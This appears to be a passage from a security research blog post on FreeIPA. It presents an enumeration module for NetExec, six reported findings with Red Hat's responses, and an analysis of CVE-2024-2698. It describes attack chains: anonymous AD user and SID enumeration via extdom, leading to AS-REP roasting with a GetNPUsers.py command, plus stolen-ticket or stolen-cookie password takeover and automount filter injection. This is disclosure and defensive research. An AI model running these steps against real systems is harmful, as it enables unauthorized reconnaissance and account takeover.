We considered adding FreeIPA support to `nxc ldap` itself, but there was very little to reuse. Almost every query would have needed a second version, and the 37 modules that come with it were mostly written for AD. We also didn't want a tool that logs in and then quietly finds nothing.

We developed a separate protocol, `ipa_ldap`. It uses FreeIPA's own schema, and fixes the login and reading problems above:

```plaintext
$ nxc ipa_ldap dc02.dev.xenon.com -u auditor -p <password> --dc-list
[*] 389-Directory/2.9.0 B2026.322.0000 (name:DC02) (domain:dev.xenon.com) (domain level:1)
[+] dev.xenon.com\auditor:<password>
dc02.dev.xenon.com (KDC, KPASSWD, KEYS, CA, OTPD, HTTP, ADTRUST, EXTID)
Trust: internal.xenon.com (internal) bidirectional S-1-5-21-3167886032-1154977786-1088930362
```

`--users`, `--groups`, and `--computers`, which gave us nothing useful earlier, now return results:

```plaintext
$ nxc ipa_ldap dc02.dev.xenon.com -u auditor -p <password> --users admin auditor
[*] Enumerated 2 domain users: dev.xenon.com
-Username-                    -Last PW Set-       -Status-  -Description-
admin                         2026-12-22 08:37:55
auditor                       2026-12-22 15:55:35

$ nxc ipa_ldap dc02.dev.xenon.com -u auditor -p <password> --groups
-Group-                                  -Members- -Description-
admins                                   1         Account administrators group
ipausers                                 3         Default group for all users
editors                                  -         Limited admins who can edit other users
trust admins                             1         Trusts administrators group

$ nxc ipa_ldap dc02.dev.xenon.com -u auditor -p <password> --computers
[*] Total records returned: 3
dc02.dev.xenon.com
ci01.dev.xenon.com                       6.12.121+deb13-amd64
dev01.dev.xenon.com                      6.12.121+deb13-amd64
```

You can log in with a password, or with a Kerberos ticket through `-k` and `--use-kcache`. For AD users, the `ldap` ticket has to be in the cache already, such as from `kvno`. Without an ID override, they're still refused, [as before](#across-the-trust).

> We'll submit the full code to NetExec as a pull request. For now, these are the parts that matter.

Before it sends a password anywhere, it checks that the server is FreeIPA. It does this by looking for `ipaDomainLevel`, which [FreeIPA adds to the root DSE](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-slapi-plugins/topology/topology_init.c#L283):

```python
if "ipaDomainLevel" not in self.root_dse:
    self.logger.fail("Not a FreeIPA server (no ipaDomainLevel in the root DSE), use the ldap protocol for Active Directory")
    return False
```

If we point it at the domain controller on the other side of the trust, it goes no further:

```plaintext
$ nxc ipa_ldap 10.5.10.3 -u auditor -p <password>
[-] Not a FreeIPA server (no ipaDomainLevel in the root DSE), use the ldap protocol for Active Directory
```

For password logins, it builds the DN for you, so you can just use `-u auditor`:

```python
def user_dn(self, username):
    # A full DN is used as is, "=" is not allowed in FreeIPA user names
    if not username or "=" in username:
        return username
    escaped = re.sub(r'([,+"\\<>;#])', r"\\\1", username)
    return f"uid={escaped},cn=users,cn=accounts,{self.base_dn}"
```

Kerberos logins go through a small helper, which works around the bugs from [Impacket Considerations](#impacket-considerations) so that we don't have to modify Impacket itself. It accepts both tags in the reply to a login:

```python
# getKerberosTGT decodes with EncASRepPart(): hand it a map that accepts both tags, as RFC 4120 permits
kerberosv5.EncASRepPart = lambda: TagMap({spec.tagSet: spec for spec in (EncASRepPart(), EncTGSRepPart())})
```

It adds the missing [checksum](#the-missing-checksum) to the request for a service ticket:

```python
# The checksum covers KDC-REQ-BODY itself, without the [4] tag it carries inside KDC-REQ
encoded_body = encoder.encode(req_body)
body_offset = 2 + (encoded_body[1] & 0x7F if encoded_body[1] & 0x80 else 0)
cksumtype = CHECKSUM_TYPES[cipher.enctype]
checksum = make_checksum(cksumtype, session_key, 6, encoded_body[body_offset:])
```

And it adds the [header](#ldap-wants-an-envelope) that LDAP expects:

```python
# GSS-API token header (RFC 2743, section 3.1) followed by the AP-REQ token id
blob = SPNEGO_NegTokenInit()
blob["MechTypes"] = [TypesMech[KRB5_MECH]]
blob["MechToken"] = bytes([ASN1_AID]) + asn1encode(KRB5_OID + b"\x01\x00" + ap_req)
```

You don't have to worry about the case of the [realm](#capital-letters-matter) either. FreeIPA [derives its base DN from the realm](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipapython/ipautil.py#L303-L307), so we do the reverse to get it back:

```python
self.domain = sanitize_dns(".".join(re.findall(r"dc=([^,]+)", self.base_dn, re.IGNORECASE)), self.logger)
self.realm = self.domain.upper()
```

If there's no `ldap` ticket in the cache, Impacket takes one for another service on the same host and renames it. That [doesn't work here](#does-altservice-work-now), so `ipa_ldap` only accepts an exact match. If there isn't one, it uses the TGT to request the right ticket:

```python
credential = ccache.getCredential(server, anySPN=False) if ccache else None
```

We tested this with a cache that only had a TGT and an `HTTP` ticket. The first run is from before the change, and the second is from after:

```plaintext
# before the change
$ nxc ipa_ldap dc02.dev.xenon.com --use-kcache
[-] dev.xenon.com\auditor from ccache invalidCredentials

# after the change
$ nxc ipa_ldap dc02.dev.xenon.com --use-kcache
[+] dev.xenon.com\auditor from ccache
```

Searches are now sent once, and read until the final message:

```python
self.send(request, controls)
response = []
while True:
    messages = self.recv()
    if not messages:
        raise ConnectionResetError("Connection closed by the server")
    response.extend(messages)
    if not isinstance(request, ldapasn1_impacket.SearchRequest) or messages[-1]["protocolOp"].getName() == "searchResDone":
        return response
```

We performed the two-search test 40 times on each port:

```plaintext
$ python desync_fixed.py
ldaps://10.5.20.4 {'search 1 correct': 40, 'search 2 correct': 40}
ldap://10.5.20.4 {'search 1 correct': 40, 'search 2 correct': 40}
```

After that, it was mostly a matter of using the right filters:

```python
search_filter = "(objectClass=posixAccount)"
# ...
users = self.search(search_filter, ["uid", "krbLastPwdChange", "nsAccountLock", "description"], f"cn=users,cn=accounts,{self.base_dn}")
if not users:
    self.no_entries("users")
```

There's one more thing that LDAP doesn't tell you. If you aren't allowed to see an entry, the server leaves it out without saying so. We made sure that an empty result mentions this:

```python
def no_entries(self, what):
    # Access control hides entries silently, so an empty answer does not prove absence
    self.logger.fail(f"No {what} returned: nothing there, or this account may not read it")
```

We observed this with the password policy. FreeIPA [creates one](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/kerberos.ldif#L21-L25) during installation, but our user isn't allowed to read it:

```plaintext
$ nxc ipa_ldap dc02.dev.xenon.com -u auditor -p <password> --pass-pol
[-] No password policies returned: nothing there, or this account may not read it
```

Until the pull request is up, you can use stock NetExec with the DN trick, `--base-dn`, and one `--query` per command, or go straight to `ldapsearch`.

## Dubious Findings

We reported six findings in FreeIPA 4.13.4 to Red Hat Product Security in December 2026. In its response to us, Red Hat's engineering team said it didn't consider any of the six to be vulnerabilities.

| Finding | What it needs | Red Hat's view |
| --- | --- | --- |
| [AD users can be looked up anonymously](#anonymous-ad-lookups) | Access to LDAP, and an AD trust | Hardening opportunity |
| [Password change without the old password](#a-password-change-without-the-old-password) | The user's session or ticket | Expected LDAP behavior |
| [Keytabs skip the password policy](#one-letter-passwords) | The user's own credentials | Functional bug |
| [Sessions survive a logout](#logged-out-still-in) | A copy of the session cookie | Not a vulnerability, but session handling may be improved |
| [Certificates can be listed anonymously](#everyones-certificates) | Access to HTTPS | Hardening, for Dogtag to handle |
| [Automount keys aren't escaped](#a-star-in-the-filter) | Any user account | Should be hardened, but changing the keys needs a trusted role |

Red Hat encouraged us to raise the hardening suggestions publicly with the FreeIPA and Dogtag projects. The descriptions below reflect what we observed in our 4.13.4 lab.

### Anonymous AD Lookups

FreeIPA's clients need to resolve users from the trusted AD domain. They do this through an extended LDAP operation called `extdom`, where the FreeIPA server looks up the user in AD for them. The operation limits how many requests can run at once, but doesn't check who is asking:

[daemons/ipa-slapi-plugins/ipa-extdom-extop/ipa_extdom_extop.c *L239–L263*](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-slapi-plugins/ipa-extdom-extop/ipa_extdom_extop.c#L239-L263)
{: .code-source}

```c
if (slapi_counter_get_value(ctx->extdom_instance_counter)
        > ctx->extdom_max_instances) {
    rc = LDAP_BUSY;
    // ...
}
// ...
ret = parse_request_data(req_val, &req);
// ...
ret = check_request(req, version);
// ...
ret = handle_request(ctx, req, &ret_val);
```

Without logging in, we asked for `labadmin` and got their groups in AD, including Domain Admins and Enterprise Admins. It also accepts SIDs, so we could go through them one by one:

```plaintext
RID 500  -> internal.xenon.com\administrator
RID 502  -> internal.xenon.com\krbtgt
RID 512  -> internal.xenon.com\domain admins
RID 1104 -> internal.xenon.com\domainuser
RID 1105 -> internal.xenon.com\labadmin
```

This matters when an attacker is on the network, but doesn't have an account yet. Say that AD is locked down, so `dc01` doesn't answer anonymous queries, but `dc02` can be reached over LDAP. The attacker can then:

1. Go through the RIDs on `dc02` to get a list of AD usernames
2. Ask for the groups of each user, to find the ones in Domain Admins
3. Try a few common passwords against those users on `dc01`

![dc01 refuses to answer an attacker without an account. dc02 accepts the same question, asks dc01 on their behalf, and passes the answer back](../assets/img/lost-in-another-realm/extdom-lookup.svg)

Without the list, they'd have to guess usernames as well. Restricting anonymous access in AD doesn't help, as it's FreeIPA that gives out the answers.

They may not even have to try passwords against `dc01`. For each user, `extdom` also returns the `userAccountControl` value from AD. This is part of what we got for `kc-reader`, without logging in:

```plaintext
objectSIDString       S-1-5-21-3167886032-1154977786-1088930362-1602
userPrincipalName     kc-reader@INTERNAL.XENON.COM
adUserAccountControl  66048
originalDN            CN=kc-reader,CN=Users,DC=internal,DC=xenon,DC=com
```

One of the flags in it, [`DONT_REQ_PREAUTH` (`0x400000`)](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/useraccountcontrol-manipulate-account-properties), marks accounts that don't need Kerberos pre-authentication. `kc-reader` doesn't have it, but any account that does can be [AS-REP roasted](https://attack.mitre.org/techniques/T1558/004/). `dc01` will send a reply that's partly encrypted with a key made from the user's password, to anyone who asks:

```plaintext
$ GetNPUsers.py -no-pass -usersfile users.txt -dc-ip 10.5.10.3 internal.xenon.com/
```

The attacker can then crack that reply offline, where there's no lockout policy to stop them. Normally, finding these accounts takes a login to AD, or trying one username after another. Here, FreeIPA tells them which ones to ask for.

These are still only leads. The attacker needs a weak password to get any further, or an account without pre-authentication and a password that can be cracked. Guessing at the KDC also counts towards AD's own lockout policy.

Red Hat pointed out that identity lookups like this are generally available without authentication in POSIX environments. It's different from what AD admins may expect though, as FreeIPA answers these even if AD itself doesn't allow anonymous enumeration.

However, this contradicts what FreeIPA says about its own users. As of 4.13.4, their SIDs are [hidden from anyone who isn't logged in](#389-directory-server), and a comment in the source code explains why:

[ipaserver/plugins/user.py *L206–L208*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/user.py#L206-L208)
{: .code-source}

```python
# ipaNTSecurityIdentifier is deliberately NOT here: exposing SIDs to
# anonymous binds aids enumeration and SID-based attacks. It is read
# by authenticated clients via "System: Read User IPA Attributes".
```

`extdom` allows exactly that for AD users. Their SIDs can be looked up and enumerated without logging in, on the same server and in the same version.

### A Password Change Without the Old Password

`ipa passwd` needs the current password, and the second factor (`--otp`) if the account requires one. However, users are also allowed to write to their own password attribute:

[install/share/default-aci.ldif *L51*](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/default-aci.ldif#L51)
{: .code-source}

```yaml
aci: (targetattr = "userpassword || krbprincipalkey || sambalmpassword || sambantpassword")(version 3.0; acl "selfservice:Self can write own password"; allow (write) (userdn="ldap:///self" and userdn="ldap:///all");)
```

`ipa user-mod` (`user_mod` in the API) uses this to set a new password directly, and never asks for the old one:

| Request, from the user's own session | Result |
| --- | --- |
| `passwd` with the wrong current password | Refused |
| `user_mod` with only a new password | Password changed |

Here's how that compares with `ipa passwd`, and with requesting a keytab, which is [the next finding](#one-letter-passwords):

![ipa passwd checks the old password, the second factor and the password policy. ipa user-mod only applies the policy, and a keytab request applies none of them](../assets/img/lost-in-another-realm/password-paths.svg)

This matters when an attacker has a user's session, but not their password. Say that someone from the database team logs in to `dev01` over SSH with their password. SSSD gets a TGT for them, and leaves it on the host for single sign-on. If an attacker gets root on `dev01` after that, they've missed the password, but they can still:

1. Copy the user's TGT from the host
2. Use it to sign in to the FreeIPA API as them
3. Set a new password with `user_mod`, without knowing the old one

The TGT [expires after a day](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/kerberos.ldif#L17) by default, but the new password keeps working after that, and gives the attacker everything that the user can access, including `sudo` on the other database servers. The same goes for a session cookie taken from the user's browser. If `ipa passwd` were the only way to change it, neither would be enough.

There are a few limits. The user is likely to notice when their old password stops working, the minimum password lifetime can delay the change, and an account with OTP still needs a code to log in with the new password.

Red Hat's position is that a change that passes the access controls already comes from an authenticated connection, which is how LDAP is supposed to work.

### One-Letter Passwords

Users can also create a keytab for themselves, with keys made from a password of their choice. When they do, FreeIPA only checks that the password isn't too long:

[daemons/ipa-slapi-plugins/ipa-pwd-extop/ipa_pwd_extop.c *L1710–L1718*](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-slapi-plugins/ipa-pwd-extop/ipa_pwd_extop.c#L1710-L1718)
{: .code-source}

```c
if (password != NULL) {
    /* if password was passed-in, check its length */
    rc = ipapwd_check_max_pwd_len(strlen(password), &err_msg);
    // ...
}
```

Our policy requires at least 8 characters, so a normal change to `a` was refused. We then set the same password through a keytab request, and it worked with `kinit`:

```plaintext
change_password -> policy-error
getkeytab       -> 0 (success)
kinit           -> TGT issued
```

This only changes the Kerberos keys, so the user ends up with one password for Kerberos and another for LDAP.

The risk here is that a policy can't be relied on. Say that a company requires long passwords, and someone from the database team is tired of typing theirs:

1. They set a short password on their own account through a keytab request
2. The policy in FreeIPA still looks the same, and nothing tells the administrators that this account doesn't follow it
3. An attacker who tries common passwords against the KDC gets in as that user, with their `sudo` access on the database servers

An attacker can't use this to weaken someone else's account without already having access to it, and FreeIPA still [locks accounts](#389-directory-server) after too many failed attempts. Red Hat considers it a functional bug.

### Logged Out, Still In

Logging out of the Web UI clears the cookie in the browser, but nothing is revoked on the server:

[ipaserver/plugins/session.py *L27–L36*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/session.py#L27-L36)
{: .code-source}

```python
def execute(self, *args, **options):
    ccache_name = getattr(context, 'ccache_name', None)
    # ...
        delattr(context, 'ccache_name')

    setattr(context, 'logout_cookie', 'MagBearerToken=')

    return dict(result=None)
```

We kept a copy of the cookie, and used it again after each of these:

| What happened | Does the copy still work? |
| --- | --- |
| The user logged out | Yes |
| An administrator reset the user's password | Yes |
| An administrator disabled the user | No |

This matters most when someone is trying to get an attacker out. Say that malware on a user's laptop copies the cookies from their browser. The user notices something odd and logs out, and an administrator resets their password:

1. The attacker's copy of the cookie still works, so they can keep using the API as that user
2. They can then [set a new password](#a-password-change-without-the-old-password) with `user_mod`, over the one that the administrator just chose
3. The session eventually expires, but the attacker now has a password that works

![After an attacker copies the cookie, they stay in when the user logs out, when an administrator resets the password, and after the session expires. Disabling the account locks them out](../assets/img/lost-in-another-realm/stolen-session.svg)

The minimum password lifetime doesn't get in the way either, as it's [skipped after a reset by an administrator](https://github.com/freeipa/freeipa/blob/release-4-13-4/util/ipa_pwd.c#L555-L568).

The attacker needs to have the cookie before any of this, and the session only lets them do what the user can. Red Hat told us that similar reports weren't treated as vulnerabilities either, and that they're looking at improving session handling in future versions. Until then, resetting the password isn't enough if you think that a session was stolen. Disable the account as well, at least until the session expires.

### Everyone's Certificates

We mentioned earlier that a client certificate is [optional for Dogtag's REST API](#dogtag). Some of it doesn't need any login at all, including the list of every certificate that was issued:

```plaintext
$ curl -sk 'https://dc02.dev.xenon.com/ca/rest/certs?size=3' \
      -H 'Accept: application/json' | jq -r '.entries[].SubjectDN'
CN=Certificate Authority,O=DEV.XENON.COM
CN=OCSP Subsystem,O=DEV.XENON.COM
CN=dc02.dev.xenon.com,O=DEV.XENON.COM
```

Each host or service with a certificate shows up here by name. Say that an attacker can only reach the Web UI, such as when it's exposed to the internet for remote staff. Without an account, they can:

1. Download the list of certificates
2. Collect the hostnames from it, which could include internal ones like `vpn`, `gitlab`, or `backup`
3. Use them to choose what to go after next, or to make a phishing page look more convincing

They'd normally need access to the internal DNS or a network scan to learn these. It doesn't give them access to any of the hosts, and the certificates themselves aren't secret, as their private keys aren't included. Public certificate authorities also [publish what they issue](https://certificate.transparency.dev/), but an internal one usually isn't expected to.

As this comes from Dogtag, Red Hat sees it as something to harden there, and not as a vulnerability in FreeIPA.

### A Star in the Filter

FreeIPA can store [automount](https://docs.kernel.org/filesystems/autofs.html) maps, which tell hosts where to mount network shares from. If a key can't be found by its exact name, it's placed into an LDAP search filter as is:

[ipaserver/plugins/automount.py *L554–L558*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/automount.py#L554-L558)
{: .code-source}

```python
if kwargs.get('automountinformation', False):
    sfilter = '(&(automountkey=%s)(automountinformation=%s))' % \
        (kwargs['automountkey'], kwargs['automountinformation'])
else:
    sfilter = '(automountkey=%s)' % kwargs['automountkey']
```

Characters with a special meaning in a filter therefore keep that meaning. We created a key named `/pocexport`, and looked it up as a regular user:

| Key we asked for | Result |
| --- | --- |
| `/pocexport` | The entry |
| `/*` | The same entry, through a wildcard |
| `)(automountinformation=` | `Bad search filter` |

For most users, this doesn't lead anywhere, as the lookup only returns entries that [anyone can read](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/automount.py#L226-L231) anyway. However, the same lookup is used to change and [delete](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/automount.py#L704-L741) keys. Say that a company has a self-service page for network shares, which passes the name of a share on to FreeIPA with a privileged account:

1. A user asks the page to delete the share `/*`
2. FreeIPA doesn't find a key with that name, and searches for it instead
3. If exactly one key in the map starts with `/`, it matches, and FreeIPA deletes that one

The hosts that use the map then lose a share that nobody asked to remove. With more than one match, FreeIPA [refuses the request](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/automount.py#L565-L566).

This takes a page that doesn't check its input, and a map with a single match. Anyone with direct access to that privileged account could delete the key anyway, which is why Red Hat considers the role trusted by design. They do agree that the code should be hardened.

## Don't Trust, Verify

[RFC 4120](https://www.rfc-editor.org/rfc/rfc4120) does have delegation of its own. [Proxy](https://www.rfc-editor.org/rfc/rfc4120#section-2.5) and [forwarded](https://www.rfc-editor.org/rfc/rfc4120#section-2.6) tickets let a service act on a user's behalf, but the user's client has to request them and hand them over. What Microsoft added is a way for a service to get such a ticket by itself, with the KDC deciding where it can be used.

S4U2Self and S4U2Proxy are defined in Microsoft's own specification, [MS-SFU](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/3bff5864-8135-400e-bdd9-33b552051d94), and the PAC in [MS-PAC](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/166d8064-c863-41e1-9c23-edaaa5f36962). The PAC was once submitted to the IETF, but [the draft expired in 2003](https://datatracker.ietf.org/doc/draft-brezak-win2k-krb-authz/). Everyone else works from Microsoft's documents, and each implementation can get them wrong in its own way.

### CVE-2024-2698

[CVE-2024-2698](https://access.redhat.com/security/cve/CVE-2024-2698) ([Red Hat Bugzilla #2270353](https://bugzilla.redhat.com/show_bug.cgi?id=2270353), rated [CVSS 8.8](https://access.redhat.com/security/cve/CVE-2024-2698) and [CWE-863, incorrect authorization](https://cwe.mitre.org/data/definitions/863.html)) is a clean example of a reimplementation getting it wrong.

The check in question decides whether a service can delegate to a target. It was changed when Microsoft revised the rules for which S4U2Self tickets are `forwardable`, the flag that a ticket needs before it can be used for S4U2Proxy. It's the same flag behind [Bronze Bit](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2020-17049) (CVE-2020-17049), where a compromised service could tamper with its own ticket to set it, but that's a separate bug.

To follow the new rules, MIT Kerberos 1.20 [extended its `check_allowed_to_delegate()` method](https://github.com/krb5/krb5/commit/a441fbe329ebbd7775eb5d4ccc4a05eef370f08b). If the target service is `NULL`, the KDC is only asking whether a service has *any* delegation privilege, rather than checking a specific target.

FreeIPA ported that change into `ipadb_match_acl()`. Before the fix, the function counted what it found in the service's delegation rules, and succeeded if there was anything at all:

[daemons/ipa-kdb/ipa_kdb_delegation.c *L211–L213* (release-4-11-0)](https://github.com/freeipa/freeipa/blob/release-4-11-0/daemons/ipa-kdb/ipa_kdb_delegation.c#L211-L213)
{: .code-source}

```c
if (nrules > 0) {
    kerr = 0;
}
```

Real S4U2Proxy requests went through the same function. They were accepted if the service had *any* delegation rule, even if none of them named the target. A service allowed to delegate to `ldap/dc02` could delegate anywhere. The fix splits the two cases apart. Having any rule is now only enough when the target is `NULL`. A real request goes through `ipadb_match_acl()`, which has to find a matching rule or fail with `KRB5KDC_ERR_BADOPTION`. In the code, GCD is short for general constrained delegation, the kind that uses these rules:

[daemons/ipa-kdb/ipa_kdb_delegation.c *L288–L298*](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-kdb/ipa_kdb_delegation.c#L288-L298)
{: .code-source}

```c
/* If target service principal is NULL, and the impersonating service has
 * at least one GCD rule, then succeed. */
if (!proxy) {
    bool has_gcd_rules;
    kerr = ipadb_has_acl(kcontext, ldap_gcd_acl, &has_gcd_rules);
    if (!kerr)
        kerr = has_gcd_rules ? 0 : KRB5KDC_ERR_BADOPTION;
} else if (client) {
    kerr = ipadb_match_acl(kcontext, ldap_gcd_acl, client, proxy);
}
```

For a service that can only delegate to `ldap/dc02`, the difference looks like this:

![A service that is only allowed to reach ldap/dc02 asks for a ticket to cifs/fileserver. Before the fix the KDC issued it, because the service had a rule for something else. After the fix it refuses](../assets/img/lost-in-another-realm/cve-2024-2698.svg)

The fix is commit [`3b58080f`](https://github.com/freeipa/freeipa/commit/3b58080f67eb940023d612aabd30533f1dc9387f), "kdb: fix vulnerability in GCD rules handling", released in [FreeIPA 4.11.2](https://www.freeipa.org/release-notes/4-11-2.html) and [4.12.1](https://www.freeipa.org/release-notes/4-12-1.html). Red Hat also shipped fixes for [RHEL 8](https://access.redhat.com/errata/RHSA-2024:3755) and [RHEL 9](https://access.redhat.com/errata/RHSA-2024:3754). On RHEL, check the full installed package release against the relevant advisory. The upstream version alone can be misleading.

To exploit it, an attacker needs the key of a service with at least one delegation rule. If that service is also marked `ok-to-auth-as-delegate`, it can impersonate any user that can be delegated. Without the flag, the attacker has to wait for a user to authenticate to the service with a forwardable ticket. [Red Hat notes](https://access.redhat.com/security/cve/CVE-2024-2698) that default installs aren't affected, because the only services with delegation rules are the IPA servers themselves. Where it does apply, the [original report](https://bugzilla.redhat.com/show_bug.cgi?id=2270353) describes it as a way to compromise the whole domain.

## Conclusions and Related Work

Much of the Kerberos research we drew on focuses on Active Directory. Examples include Elad Shamir's [Wagging the Dog](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html) and harmj0y's [S4U2Pwnage](https://blog.harmj0y.net/activedirectory/s4u2pwnage/) and [Another Word on Delegation](https://specterops.io/blog/2018/10/25/another-word-on-delegation/). We saw the same focus in Impacket and NetExec and in detection guides. Stephan Wolfert's [Detecting Resource-Based Constrained Delegation Abuse](https://swolfsec.github.io/2023-11-29-Detecting-Resource-Based-Constrained-Delegation) and Dylan Davis and Eric Esquivel's [Active Directory Attack Detections](https://dylansec.com/detect-ad-attacks-pt1), which covers Impacket and NetExec, both rely on events that only Windows logs.

AD research gave us the questions to ask. FreeIPA's source code and logs helped us answer them. Even with the same protocol, the two systems differ in how the KDC and directory work and how services get their keys. That last detail explained why our two tests with the renamed ticket gave different results.

FreeIPA has had some attention too. SpecterOps' [Attacking FreeIPA](https://specterops.io/blog/2019/11/25/attacking-freeipa-part-i-authentication/) series covers it from an attacker's perspective, and PT SWARM's [IPAHound](https://swarm.ptsecurity.com/thinking-in-graphs-with-ipahound/) does for FreeIPA what BloodHound does for AD. For detections, there are write-ups in Russian by [RED Security SOC](https://habr.com/ru/articles/905112), [R-Vision](https://habr.com/ru/companies/rvision/articles/825086/), and [BI.ZONE](https://habr.com/ru/articles/922540), and a 2026 conference paper, [Attacks on FreeIPA and Detection Mechanisms](https://ieeexplore.ieee.org/document/11706568). That's still a small body of work next to AD's.

In the [second part](/found-in-another-realm.html), we switch sides and look for traces of our tests in the FreeIPA server logs.
